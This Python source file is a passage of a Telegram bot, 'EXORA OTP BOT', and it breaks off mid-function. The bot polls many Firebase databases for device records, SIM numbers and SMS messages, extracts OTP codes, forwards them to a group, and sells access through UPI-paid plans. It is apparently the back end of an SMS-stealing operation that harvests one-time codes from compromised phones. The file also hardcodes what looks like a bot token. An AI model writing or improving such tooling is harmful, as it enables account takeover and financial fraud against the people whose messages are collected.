

#!/usr/bin/env python3
"""
EXORA OTP BOT — FINAL COMPLETE FIXED
"""

import os
import re
import json
import time
import asyncio
import logging
import gc
from html import escape as html_escape
from collections import Counter
from datetime import datetime
from typing import Optional, Dict, List, Tuple

import aiohttp
from telegram import (
    Bot,
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
)
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

try:
    import asyncpg
except ImportError:
    asyncpg = None

# ============================================================
# CONFIG
# ============================================================
BOT_TOKEN = os.getenv(
    "BOT_TOKEN",
    "9005541318:AAEHHRTqjMs2cLwyp5m7cY1y8nhRQCMlj68",
).strip()
ADMIN_IDS = [
    int(x)
    for x in os.getenv("ADMIN_IDS", "8609011345,9101791807").split(",")
    if x.strip()
]
DATABASE_URL = os.getenv("DATABASE_URL", "").strip()

BRAND_NAME = "EXORA OTP BOT"

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
logger = logging.getLogger("FirebaseSMSBot")

# ============================================================
# CONSTANTS
# ============================================================
FB_REQUEST_TIMEOUT = 10
FB_RETRY_MAX = 1
FB_RETRY_BACKOFF = 1.2
FB_CLIENTS_MAX_BYTES = 50 * 1024 * 1024
FB_MESSAGES_LIMIT = 5
MAX_FIREBASES = 40
SMS_MONITOR_INTERVAL = 1
SMS_MONITOR_DURATION = 300
SMS_MONITOR_IDLE_TIMEOUT = 600
ADMIN_PANEL_EDIT_INTERVAL = 5

NEW_USER_TRIAL_MINUTES = 15
NEW_USER_TRIAL_SECONDS = NEW_USER_TRIAL_MINUTES * 60

REFERRAL_HOURS = 1
REFERRAL_SECONDS = REFERRAL_HOURS * 3600

GIFT_ACCESS_MAX_HOURS = 24 * 365

FORCE_JOIN_FILE = os.getenv("FORCE_JOIN_FILE", "force_join_channels.json")
USER_IDS_FILE = os.getenv("USER_IDS_FILE", "bot_users.json")
MAINTENANCE_FILE = os.getenv("MAINTENANCE_FILE", "maintenance_mode.json")
GLOBAL_FB_FILE = os.getenv("GLOBAL_FB_FILE", "global_firebases.json")
GLOBAL_DEVICE_CACHE_FILE = os.getenv(
    "GLOBAL_DEVICE_CACHE_FILE", "global_devices_cache.json"
)
REFERRAL_DB_FILE = os.getenv("REFERRAL_DB_FILE", "referrals.json")
OTP_GROUP_FILE = os.getenv("OTP_GROUP_FILE", "otp_group.json")
SETTINGS_FILE = os.getenv("SETTINGS_FILE", "bot_settings.json")

ACCESS_CHECK_INTERVAL = 30
ADMIN_DEVICE_REFRESH_INTERVAL = 180

DEFAULT_CHANNELS = [
    {
        "id": "@EXORxPANEL",
        "label": "@EXORxPANEL",
        "url": "https://t.me/EXOR_PANEL",
    },
]

DEFAULT_PLANS = [
    {"hours": 24, "price": 20},
    {"hours": 168, "price": 100},
    {"hours": 720, "price": 300},
]


# ============================================================
# ATOMIC FILE HELPER
# ============================================================
def _atomic_json_save(path: str, data):
    try:
        tmp = f"{path}.tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(data, fh, ensure_ascii=False, indent=2)
        os.replace(tmp, path)
    except OSError as exc:
        logger.warning("could not save %s: %s", path, exc)


# ============================================================
# NEON POSTGRES LAYER
# ============================================================
db_pool = None
db_write_queue: Optional[asyncio.Queue] = None
db_writer_task: Optional[asyncio.Task] = None


def _db_enabled() -> bool:
    return bool(db_pool is not None and asyncpg is not None)


def db_queue_user(uid: int):
    if _db_enabled() and db_write_queue is not None:
        try:
            db_write_queue.put_nowait(("user", int(uid)))
        except Exception:
            pass


def db_queue_referral(uid: int):
    if _db_enabled() and db_write_queue is not None:
        try:
            rec = REFERRAL_DB.get(str(uid))
            if isinstance(rec, dict):
                db_write_queue.put_nowait(
                    ("referral", (str(uid), json.loads(json.dumps(rec))))
                )
        except Exception:
            pass


def db_queue_kv(key: str, value):
    if _db_enabled() and db_write_queue is not None:
        try:
            db_write_queue.put_nowait(("kv", (key, json.loads(json.dumps(value)))))
        except Exception:
            pass


def _db_queue_all_referrals():
    if _db_enabled() and db_write_queue is not None:
        for suid, rec in list(REFERRAL_DB.items()):
            if isinstance(rec, dict):
                db_queue_referral(int(suid))


async def _db_writer_loop():
    while True:
        try:
            kind, payload = await db_write_queue.get()
            if db_pool is None:
                db_write_queue.task_done()
                continue
            async with db_pool.acquire() as conn:
                if kind == "user":
                    await conn.execute(
                        "INSERT INTO bot_users(user_id) VALUES($1) ON CONFLICT DO NOTHING",
                        payload,
                    )
                elif kind == "referral":
                    uid_str, data = payload
                    await conn.execute(
                        """
                        INSERT INTO referrals(user_id, data, updated_at)
                        VALUES($1, $2::jsonb, NOW())
                        ON CONFLICT(user_id) DO UPDATE
                        SET data = $2::jsonb, updated_at = NOW()
                        """,
                        int(uid_str),
                        json.dumps(data),
                    )
                elif kind == "kv":
                    key, value = payload
                    await conn.execute(
                        """
                        INSERT INTO bot_kv(key, value, updated_at)
                        VALUES($1, $2::jsonb, NOW())
                        ON CONFLICT(key) DO UPDATE
                        SET value = $2::jsonb, updated_at = NOW()
                        """,
                        key,
                        json.dumps(value),
                    )
            db_write_queue.task_done()
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("DB writer error: %s", exc)
            try:
                db_write_queue.task_done()
            except Exception:
                pass
            await asyncio.sleep(0.5)


async def _db_migrate_local_json_to_neon():
    try:
        local_users = _load_user_ids()
        local_ref = _load_referral_db()
        local_fb = _load_global_firebases()
        local_ch = _load_required_channels()
        local_otp = _load_otp_group()
        local_set = _load_bot_settings()
        local_maint = _load_maintenance_mode()

        if local_users:
            known_users.update(local_users)
            async with db_pool.acquire() as conn:
                await conn.executemany(
                    "INSERT INTO bot_users(user_id) VALUES($1) ON CONFLICT DO NOTHING",
                    [(int(u),) for u in local_users],
                )
        if local_ref:
            async with db_pool.acquire() as conn:
                for suid, rec in local_ref.items():
                    if isinstance(rec, dict):
                        rec["new_trial_used"] = True
                        rec["ever_had_access"] = True
                        REFERRAL_DB[suid] = rec
                        await conn.execute(
                            """
                            INSERT INTO referrals(user_id, data, updated_at)
                            VALUES($1, $2::jsonb, NOW())
                            ON CONFLICT(user_id) DO UPDATE
                            SET data = $2::jsonb, updated_at = NOW()
                            """,
                            int(suid),
                            json.dumps(rec),
                        )
        async with db_pool.acquire() as conn:
            if local_ch:
                await conn.execute(
                    "INSERT INTO bot_kv(key, value) VALUES($1, $2::jsonb) ON CONFLICT(key) DO UPDATE SET value=$2::jsonb",
                    "required_channels",
                    json.dumps(local_ch),
                )
            if local_fb:
                await conn.execute(
                    "INSERT INTO bot_kv(key, value) VALUES($1, $2::jsonb) ON CONFLICT(key) DO UPDATE SET value=$2::jsonb",
                    "global_fb_list",
                    json.dumps([[u, t] for u, t in local_fb]),
                )
            if local_otp:
                await conn.execute(
                    "INSERT INTO bot_kv(key, value) VALUES($1, $2::jsonb) ON CONFLICT(key) DO UPDATE SET value=$2::jsonb",
                    "otp_group_id",
                    json.dumps(local_otp),
                )
            if local_set:
                await conn.execute(
                    "INSERT INTO bot_kv(key, value) VALUES($1, $2::jsonb) ON CONFLICT(key) DO UPDATE SET value=$2::jsonb",
                    "bot_settings",
                    json.dumps(local_set),
                )
            await conn.execute(
                "INSERT INTO bot_kv(key, value) VALUES($1, $2::jsonb) ON CONFLICT(key) DO UPDATE SET value=$2::jsonb",
                "maintenance_mode",
                json.dumps(local_maint),
            )
        logger.info("Migrated local JSON data to Neon ✅")
    except Exception as exc:
        logger.warning("local JSON -> Neon migration skipped: %s", exc)


async def _db_init_and_load():
    global db_pool, db_write_queue, db_writer_task
    global REQUIRED_CHANNELS, maintenance_mode, global_fb_list, otp_group_id, bot_settings

    if not DATABASE_URL or asyncpg is None:
        logger.warning("DATABASE_URL not set or asyncpg missing — Neon disabled!")
        return
    try:
        db_pool = await asyncpg.create_pool(
            dsn=DATABASE_URL, min_size=1, max_size=5, command_timeout=15
        )
        async with db_pool.acquire() as conn:
            await conn.execute(
                """
                CREATE TABLE IF NOT EXISTS bot_users (
                    user_id BIGINT PRIMARY KEY,
                    added_at TIMESTAMPTZ DEFAULT NOW()
                );
                CREATE TABLE IF NOT EXISTS referrals (
                    user_id BIGINT PRIMARY KEY,
                    data JSONB NOT NULL,
                    updated_at TIMESTAMPTZ DEFAULT NOW()
                );
                CREATE TABLE IF NOT EXISTS bot_kv (
                    key TEXT PRIMARY KEY,
                    value JSONB NOT NULL,
                    updated_at TIMESTAMPTZ DEFAULT NOW()
                );
                """
            )
        logger.info("Neon Postgres connected ✅")

        async with db_pool.acquire() as conn:
            rows = await conn.fetch("SELECT user_id FROM bot_users")
        for r in rows:
            known_users.add(int(r["user_id"]))

        async with db_pool.acquire() as conn:
            rows = await conn.fetch("SELECT user_id, data FROM referrals")
        for r in rows:
            try:
                data = r["data"]
                if isinstance(data, str):
                    data = json.loads(data)
                if isinstance(data, dict):
                    REFERRAL_DB[str(r["user_id"])] = data
            except Exception:
                continue

        async with db_pool.acquire() as conn:
            rows = await conn.fetch("SELECT key, value FROM bot_kv")
        kv = {}
        for r in rows:
            try:
                val = r["value"]
                if isinstance(val, str):
                    val = json.loads(val)
                kv[r["key"]] = val
            except Exception:
                continue

        if "required_channels" in kv and isinstance(kv["required_channels"], list):
            REQUIRED_CHANNELS = kv["required_channels"]
        if "maintenance_mode" in kv:
            maintenance_mode = bool(kv["maintenance_mode"])
        if "global_fb_list" in kv and isinstance(kv["global_fb_list"], list):
            global_fb_list = [
                (str(item[0]), str(item[1]))
                for item in kv["global_fb_list"]
                if isinstance(item, (list, tuple)) and len(item) >= 2
            ]
        if "otp_group_id" in kv:
            otp_group_id = kv["otp_group_id"] or None
        if "bot_settings" in kv and isinstance(kv["bot_settings"], dict):
            merged = _load_bot_settings()
            merged.update(kv["bot_settings"])
            bot_settings = merged

        if not rows:
            await _db_migrate_local_json_to_neon()

        changed = False
        for suid, rec in list(REFERRAL_DB.items()):
            if not isinstance(rec, dict):
                continue
            if not rec.get("new_trial_used"):
                rec["new_trial_used"] = True
                changed = True
            if not rec.get("ever_had_access"):
                rec["ever_had_access"] = True
                changed = True
        for uid_int in list(known_users):
            suid = str(uid_int)
            if suid not in REFERRAL_DB:
                REFERRAL_DB[suid] = {
                    "access_expires_at": 0.0,
                    "referrals": [],
                    "referred_by": None,
                    "referral_count": 0,
                    "expired_notified": False,
                    "new_trial_used": True,
                    "ever_had_access": True,
                }
                changed = True
        if changed:
            _save_referral_db()

        db_write_queue = asyncio.Queue()
        db_writer_task = asyncio.create_task(_db_writer_loop())
    except Exception as exc:
        logger.error("Neon init failed: %s", exc)
        db_pool = None


# ============================================================
# FILE LOADERS
# ============================================================
def _load_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, list):
            return [i for i in saved if isinstance(i, dict) and i.get("id")]
    except Exception:
        pass
    return list(DEFAULT_CHANNELS)


def _save_required_channels():
    _atomic_json_save(FORCE_JOIN_FILE, REQUIRED_CHANNELS)
    db_queue_kv("required_channels", REQUIRED_CHANNELS)


def _load_user_ids():
    try:
        with open(USER_IDS_FILE, "r", encoding="utf-8") as fh:
            values = json.load(fh)
        return {int(v) for v in values}
    except Exception:
        return set()


def _save_user_ids():
    _atomic_json_save(USER_IDS_FILE, sorted(known_users))


def _load_maintenance_mode() -> bool:
    try:
        with open(MAINTENANCE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", False)) if isinstance(saved, dict) else bool(saved)
    except Exception:
        return False


def _save_maintenance_mode():
    _atomic_json_save(MAINTENANCE_FILE, {"enabled": maintenance_mode})
    db_queue_kv("maintenance_mode", maintenance_mode)


def _load_otp_group() -> Optional[str]:
    try:
        with open(OTP_GROUP_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, dict) and saved.get("group_id"):
            return str(saved["group_id"]).strip()
    except Exception:
        pass
    return None


def _save_otp_group():
    _atomic_json_save(OTP_GROUP_FILE, {"group_id": otp_group_id or ""})
    db_queue_kv("otp_group_id", otp_group_id or "")


def _load_bot_settings() -> dict:
    default = {
        "upi_id": "",
        "qr_file_id": "",
        "pricing_text": "",
        "pricing_plans": [dict(p) for p in DEFAULT_PLANS],
    }
    try:
        with open(SETTINGS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            default.update(data)
    except Exception:
        pass
    if not isinstance(default.get("pricing_plans"), list) or not default.get("pricing_plans"):
        default["pricing_plans"] = [dict(p) for p in DEFAULT_PLANS]
    return default


def _save_bot_settings():
    _atomic_json_save(SETTINGS_FILE, bot_settings)
    db_queue_kv("bot_settings", bot_settings)


def _load_global_firebases():
    try:
        with open(GLOBAL_FB_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, list):
            return []
        out = []
        for i, item in enumerate(saved):
            if isinstance(item, dict) and item.get("url"):
                u = str(item["url"]).strip().rstrip("/")
                while u.endswith(".json"):
                    u = u[:-5].rstrip("/")
                if "firebaseio.com" in u or "firebasedatabase.app" in u:
                    out.append((u, str(item.get("tag") or f"FB{i + 1}")))
        return out
    except Exception:
        return []


def _save_global_firebases():
    _atomic_json_save(GLOBAL_FB_FILE, [{"url": u, "tag": t} for u, t in global_fb_list])
    db_queue_kv("global_fb_list", [[u, t] for u, t in global_fb_list])


def _retag_global_firebases():
    global global_fb_list
    global_fb_list = [(url, f"FB{i + 1}") for i, (url, _) in enumerate(global_fb_list)]


def _load_referral_db() -> Dict[str, dict]:
    try:
        with open(REFERRAL_DB_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except Exception:
        pass
    return {}


def _save_referral_db():
    _atomic_json_save(REFERRAL_DB_FILE, REFERRAL_DB)
    _db_queue_all_referrals()


# ============================================================
# GLOBAL STATE
# ============================================================
REQUIRED_CHANNELS = _load_required_channels()
maintenance_mode = _load_maintenance_mode()
global_fb_list = _load_global_firebases()
otp_group_id: Optional[str] = _load_otp_group()
bot_settings = _load_bot_settings()
_last_refresh_time: float = time.monotonic()
known_users = _load_user_ids()
user_access_state: Dict[int, bool] = {}
_referral_lock = asyncio.Lock()
REFERRAL_DB: Dict[str, dict] = _load_referral_db()

_PHONE_PATTERNS = [
    re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b"),
    re.compile(r"\b(?:phone|mobile|number)[\s:]*([6-9]\d{9})\b", re.IGNORECASE),
    re.compile(r"[^0-9]([6-9]\d{9})[^0-9]"),
]
_PHONE_RE_ANY = re.compile(r"(?:\+?91[-\s]?|0)?([6-9]\d{9})")


# ============================================================
# FAKE NUMBER FILTER & SMS SPAM FILTER
# ============================================================
def _is_valid_phone(digits: str) -> bool:
    if not digits or not isinstance(digits, str):
        return False
    digits = digits.strip()
    if len(digits) != 10 or digits[0] not in "6789":
        return False
    if len(set(digits)) == 1:
        return False
    seq_asc = "01234567890123456789"
    seq_desc = "98765432109876543210"
    if digits in seq_asc or digits in seq_desc:
        return False
    if digits in (
        "7777777777", "8888888888", "9999999999", "6666666666",
        "1234567890", "9876543210", "0000000000", "1111111111",
    ):
        return False
    if any(digits.count(d) >= 8 for d in set(digits)):
        return False
    return True


_SPAM_KEYWORDS = (
    "t.me/", "http://", "https://", "join telegram", "join channel",
    "free firebase", "otp panels", "join team", "free otp", "free camera",
    "subscribe", "promo", "offer", "loot", "click here", "download app",
    "@ror_", "@exor",
)


def _is_spam_sms(body: str, sender: str = "") -> bool:
    text = f"{body} {sender}".lower()
    for kw in _SPAM_KEYWORDS:
        if kw in text:
            return True
    return False


def _extract_phone_str(val) -> str:
    if val is None or isinstance(val, bool):
        return ""
    s = str(int(val)) if isinstance(val, (int, float)) else str(val).strip()
    if not s:
        return ""
    candidates = []
    m = _PHONE_RE_ANY.search(s)
    if m:
        candidates.append(m.group(1))
    d = re.sub(r"\D", "", s)
    if len(d) == 10:
        candidates.append(d)
    elif len(d) == 12 and d.startswith("91"):
        candidates.append(d[2:])
    elif len(d) == 11 and d.startswith("0"):
        candidates.append(d[1:])
    for c in candidates:
        if _is_valid_phone(c):
            return c
    return ""


_PHONE_KEYS = (
    "mobno", "mob_no", "mob", "mobile", "mobileno", "mobile_no",
    "phone", "phoneno", "phone_no", "phone_number", "phonenumber",
    "simno", "sim_no", "sim_number", "msisdn", "tel", "telephone",
    "receiver", "receiver_number", "device_number",
)


def _find_phone_deep(obj) -> str:
    if not isinstance(obj, dict):
        return ""
    for k, v in obj.items():
        if str(k).strip().lower() in _PHONE_KEYS:
            p = _extract_phone_str(v)
            if p:
                return p
    for key in ("deviceInfo", "simInfo", "sim", "telephony"):
        sub = obj.get(key)
        if isinstance(sub, dict):
            p = _find_phone_deep(sub)
            if p:
                return p
    return ""


def extract_phone_from_messages(msgs) -> Optional[str]:
    try:
        if not isinstance(msgs, dict):
            return None
        counts = Counter()
        for m in _newest_messages(msgs, limit=15):
            if not isinstance(m, dict):
                continue
            body = _extract_msg_body(m)
            sender = _extract_msg_sender(m)
            if _is_spam_sms(body, sender):
                continue
            # Check receiver/phone fields in message dict
            deep_p = _find_phone_deep(m)
            if deep_p:
                counts[deep_p] += 2
            # Check body patterns
            for pat in _PHONE_PATTERNS:
                for num in pat.findall(body):
                    d = re.sub(r"\D", "", num)
                    if len(d) == 10 and _is_valid_phone(d):
                        counts[d] += 1
                    elif len(d) == 12 and d.startswith("91") and _is_valid_phone(d[2:]):
                        counts[d[2:]] += 1
        return counts.most_common(1)[0][0] if counts else None
    except Exception:
        return None


# ============================================================
# REFERRAL / ACCESS DB HELPERS
# ============================================================
def _ensure_user_record(user_id: int, is_new_user: Optional[bool] = None) -> dict:
    uid = str(user_id)
    if is_new_user is None:
        is_new_user = (user_id not in known_users) and (uid not in REFERRAL_DB)

    if uid not in REFERRAL_DB:
        REFERRAL_DB[uid] = {
            "access_expires_at": 0.0,
            "referrals": [],
            "referred_by": None,
            "referral_count": 0,
            "expired_notified": False,
            "new_trial_used": not is_new_user,
            "ever_had_access": not is_new_user,
        }
    else:
        rec = REFERRAL_DB[uid]
        rec.setdefault("access_expires_at", 0.0)
        rec.setdefault("referrals", [])
        rec.setdefault("referred_by", None)
        rec.setdefault("referral_count", len(rec.get("referrals", [])))
        rec.setdefault("expired_notified", False)
        if "new_trial_used" not in rec:
            rec["new_trial_used"] = True
        if "ever_had_access" not in rec:
            rec["ever_had_access"] = bool(
                rec.get("access_expires_at", 0.0) > 0
                or rec.get("referral_count", 0) > 0
                or user_id in known_users
            )
        if rec.get("access_expires_at", 0.0) > 0:
            rec["ever_had_access"] = True
    return REFERRAL_DB[uid]


def get_remaining_seconds(user_id: int) -> float:
    if user_id in ADMIN_IDS:
        return float("inf")
    rec = _ensure_user_record(user_id, is_new_user=False)
    return max(0.0, rec.get("access_expires_at", 0.0) - time.time())


def has_access(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    return get_remaining_seconds(user_id) > 0


def format_duration_seconds(seconds: int) -> str:
    try:
        seconds = int(seconds)
    except Exception:
        seconds = 0
    if seconds <= 0:
        return "0m"
    tm = seconds // 60
    h, m = tm // 60, tm % 60
    if h > 0 and m > 0:
        return f"{h}h {m}m"
    if h > 0:
        return f"{h}h"
    if m > 0:
        return f"{m}m"
    return f"{seconds}s"


def format_remaining_time(user_id: int) -> str:
    if user_id in ADMIN_IDS:
        return "Permanent ♾️"
    rem = get_remaining_seconds(user_id)
    if rem <= 0:
        return "Expired"
    return format_duration_seconds(int(rem))


def grant_access(user_id: int, seconds: int):
    rec = _ensure_user_record(user_id, is_new_user=False)
    now = time.time()
    cur = rec.get("access_expires_at", 0.0)
    rec["access_expires_at"] = (now + seconds) if cur < now else (cur + seconds)
    rec["expired_notified"] = False
    rec["new_trial_used"] = True
    rec["ever_had_access"] = True
    _save_referral_db()
    db_queue_referral(user_id)


def revoke_access(user_id: int):
    rec = _ensure_user_record(user_id, is_new_user=False)
    rec["access_expires_at"] = 0.0
    rec["expired_notified"] = False
    _save_referral_db()
    db_queue_referral(user_id)


def claim_new_user_trial(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return False
    rec = _ensure_user_record(user_id, is_new_user=False)
    if (
        rec.get("new_trial_used")
        or rec.get("ever_had_access")
        or rec.get("access_expires_at", 0.0) > 0
    ):
        rec["new_trial_used"] = True
        rec["ever_had_access"] = True
        _save_referral_db()
        db_queue_referral(user_id)
        return False
    rec["new_trial_used"] = True
    rec["ever_had_access"] = True
    grant_access(user_id, NEW_USER_TRIAL_SECONDS)
    db_queue_referral(user_id)
    return True


async def process_referral(referrer_id: int, referred_id: int) -> dict:
    async with _referral_lock:
        if referrer_id == referred_id:
            return {"success": False, "reason": "self_referral"}
        if referrer_id in ADMIN_IDS:
            return {"success": False, "reason": "admin_referrer"}
        if str(referrer_id) not in REFERRAL_DB:
            return {"success": False, "reason": "invalid_referrer"}
        ref_rec = _ensure_user_record(referrer_id, is_new_user=False)
        new_rec = _ensure_user_record(referred_id, is_new_user=False)
        if new_rec.get("referred_by") is not None:
            return {"success": False, "reason": "already_referred"}
        if referred_id in ref_rec.get("referrals", []):
            return {"success": False, "reason": "duplicate"}
        now = time.time()
        cur = ref_rec.get("access_expires_at", 0.0)
        ref_rec["access_expires_at"] = (now + REFERRAL_SECONDS) if cur < now else (cur + REFERRAL_SECONDS)
        ref_rec["expired_notified"] = False
        ref_rec["new_trial_used"] = True
        ref_rec["ever_had_access"] = True
        ref_rec.setdefault("referrals", []).append(referred_id)
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        new_rec["referred_by"] = referrer_id
        new_rec["ever_had_access"] = True
        _save_referral_db()
        db_queue_referral(referrer_id)
        db_queue_referral(referred_id)
        return {
            "success": True,
            "reason": "ok",
            "referrer_remaining": format_remaining_time(referrer_id),
        }


# ============================================================
# PRICING PLANS HELPERS
# ============================================================
def _get_pricing_plans() -> List[dict]:
    plans = bot_settings.get("pricing_plans")
    if not isinstance(plans, list):
        plans = []
    out = []
    for p in plans:
        if isinstance(p, dict):
            try:
                h = float(p.get("hours", 0))
                pr = float(p.get("price", 0))
                if h > 0 and pr >= 0:
                    out.append({"hours": h, "price": pr})
            except Exception:
                pass
    return out


def _plan_label(plan: dict) -> str:
    h = float(plan.get("hours", 0))
    price = plan.get("price", 0)
    if h >= 24 and h % 24 == 0:
        days = int(h // 24)
        return f"{days} Day{'s' if days > 1 else ''} — ₹{price:g}"
    if h < 1:
        mins = int(h * 60)
        return f"{mins} Min — ₹{price:g}"
    return f"{h:g} Hours — ₹{price:g}"


# ============================================================
# FIREBASE HELPERS
# ============================================================
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str):
            return None
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None


def _load_global_device_cache():
    default = {"devices": {}, "online_count": 0, "offline_count": 0, "per_fb": {}, "updated_at": ""}
    try:
        with open(GLOBAL_DEVICE_CACHE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, dict) or not isinstance(saved.get("devices"), dict):
            return default
        saved.setdefault("per_fb", {})
        return saved
    except Exception:
        return default


def _save_global_device_cache(cache):
    _atomic_json_save(GLOBAL_DEVICE_CACHE_FILE, cache)


global_device_cache = _load_global_device_cache()


def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    base = base_url.rstrip("/")
    p = (path or "").strip("/")
    q = (query or "").strip().lstrip("?")
    url = f"{base}/{p}/.json" if p else f"{base}/.json"
    if q:
        url += f"?{q}"
    return url


async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT, max_bytes=FB_CLIENTS_MAX_BYTES, retries=FB_RETRY_MAX):
    last_err = ""
    for attempt in range(retries + 1):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413:
                    return None, "TOO_LARGE", "HTTP 413"
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, "TOO_LARGE", f"CL {cl}"
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, "TOO_LARGE", "too big"
                text = body.decode("utf-8", errors="ignore").strip()
                if status in (401, 403):
                    return None, "ACCESS_DENIED", f"HTTP {status}"
                if status == 404:
                    return None, "NOT_FOUND", "HTTP 404"
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "TIMEOUT", last_err
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "HTTP_ERROR", last_err
                if status >= 400:
                    return None, "HTTP_ERROR", f"HTTP {status}"
                if not text or text == "null":
                    return None, "EMPTY_DATA", "null/empty"
                try:
                    data = json.loads(text)
                except json.JSONDecodeError:
                    return None, "INVALID_JSON", "json decode"
                if data is None:
                    return None, "EMPTY_DATA", "null"
                return data, "SUCCESS", ""
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "TIMEOUT", last_err
        except aiohttp.ClientError as e:
            last_err = f"{type(e).__name__}"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "CONNECTION_ERROR", last_err
        except Exception as e:
            return None, "OTHER_ERROR", str(e)[:80]
    return None, "OTHER_ERROR", last_err or "retries exhausted"


def _get_device_name(info, cid):
    if not isinstance(info, dict):
        return cid
    for key in ("modelName", "model", "deviceName", "name"):
        v = info.get(key)
        if v and str(v).strip() and str(v) != "-":
            return str(v).strip()
    return cid


def _get_mob_no(info):
    if not isinstance(info, dict):
        return ""
    return _find_phone_deep(info)


def _newest_messages(msgs, limit=FB_MESSAGES_LIMIT):
    if not isinstance(msgs, dict):
        return []
    try:
        keys = sorted(msgs.keys(), key=lambda x: int(x), reverse=True)
    except (TypeError, ValueError):
        keys = list(msgs.keys())[::-1]
    return [msgs[k] for k in keys[:limit] if isinstance(msgs.get(k), dict)]


def _newest_with_keys(msgs, limit=FB_MESSAGES_LIMIT):
    if isinstance(msgs, list):
        out = []
        for i, value in list(enumerate(msgs))[-limit:][::-1]:
            if isinstance(value, dict):
                out.append((str(i), value))
        return out
    if not isinstance(msgs, dict):
        return []
    def _sort_token(k):
        s = str(k)
        try:
            return (0, int(s), "")
        except Exception:
            return (1, 0, s)
    keys = sorted(msgs.keys(), key=_sort_token, reverse=True)
    return [(str(k), msgs[k]) for k in keys[:limit] if isinstance(msgs.get(k), dict)]


def _extract_msg_body(m: dict) -> str:
    if not isinstance(m, dict):
        return ""
    for key in ("body", "message", "msg", "text", "content", "sms", "smsBody", "messageBody", "SMS", "msgBody"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return ""


def _extract_msg_sender(m: dict) -> str:
    if not isinstance(m, dict):
        return "Unknown"
    for key in ("sender", "from", "address", "number", "phone", "phoneNumber", "mobile", "mobNo", "src", "originator", "senderNumber", "fromNumber"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return "Unknown"


def _extract_msg_time(m: dict, fallback_key: str = "") -> str:
    if isinstance(m, dict):
        for key in ("time", "timestamp", "date", "receivedTime", "received_at", "sentTime", "dateTime", "createdAt"):
            v = m.get(key)
            if v is not None and str(v).strip():
                return _format_time(v)
    if fallback_key:
        return _format_time(fallback_key)
    return "Unknown"


# ============================================================
# OTP SYSTEM — UNTOUCHED
# ============================================================
def _extract_otp(body: str) -> Optional[str]:
    if not body:
        return None
    text = str(body).replace("\u200b", " ").replace("\u00a0", " ")
    patterns = [
        r"\b(?:OTP|code|verification|verify|login|passcode)\D{0,20}(\d{4,8})\b",
        r"\b(\d{4,8})\b(?:\D{0,20})(?:OTP|code|verification|verify|login)\b",
    ]
    for pattern in patterns:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            try:
                candidate = match.group(1)
                if candidate and candidate.isdigit() and 4 <= len(candidate) <= 8:
                    return candidate
            except Exception:
                pass
    return None


def _otp_short_message(sender: str, body: str) -> str:
    parts = [part for part in re.split(r"[-_\s]+", str(sender)) if part]
    brand = "SMS"
    for part in parts:
        p = part.strip()
        if len(p) >= 3 and p.upper() not in ("S", "VM", "MSG", "SMS"):
            brand = p
            break
    return f"{brand.title()} login code received."


# ============================================================
# FIREBASE FETCH
# ============================================================
async def _try_fetch_clients(session, fb_url: str):
    data, status, _ = await fb_get_json(session, build_fb_endpoint(fb_url, ""))
    if status == "SUCCESS" and isinstance(data, dict):
        clients = None
        devices_node = data.get("devices") if isinstance(data.get("devices"), dict) else None
        if isinstance(data.get("clients"), dict):
            clients = data["clients"]
        elif devices_node:
            clients = devices_node
        messages = data.get("messages") if isinstance(data.get("messages"), dict) else {}
        if isinstance(clients, dict) and clients:
            if isinstance(devices_node, dict) and devices_node and clients is not devices_node:
                for cid, dinfo in devices_node.items():
                    if cid in clients and isinstance(clients[cid], dict) and isinstance(dinfo, dict):
                        for k, v in dinfo.items():
                            clients[cid].setdefault(k, v)
            return clients, messages
    (cdata, cst, _), (ddata, dst, _) = await asyncio.gather(
        fb_get_json(session, build_fb_endpoint(fb_url, "clients"), max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
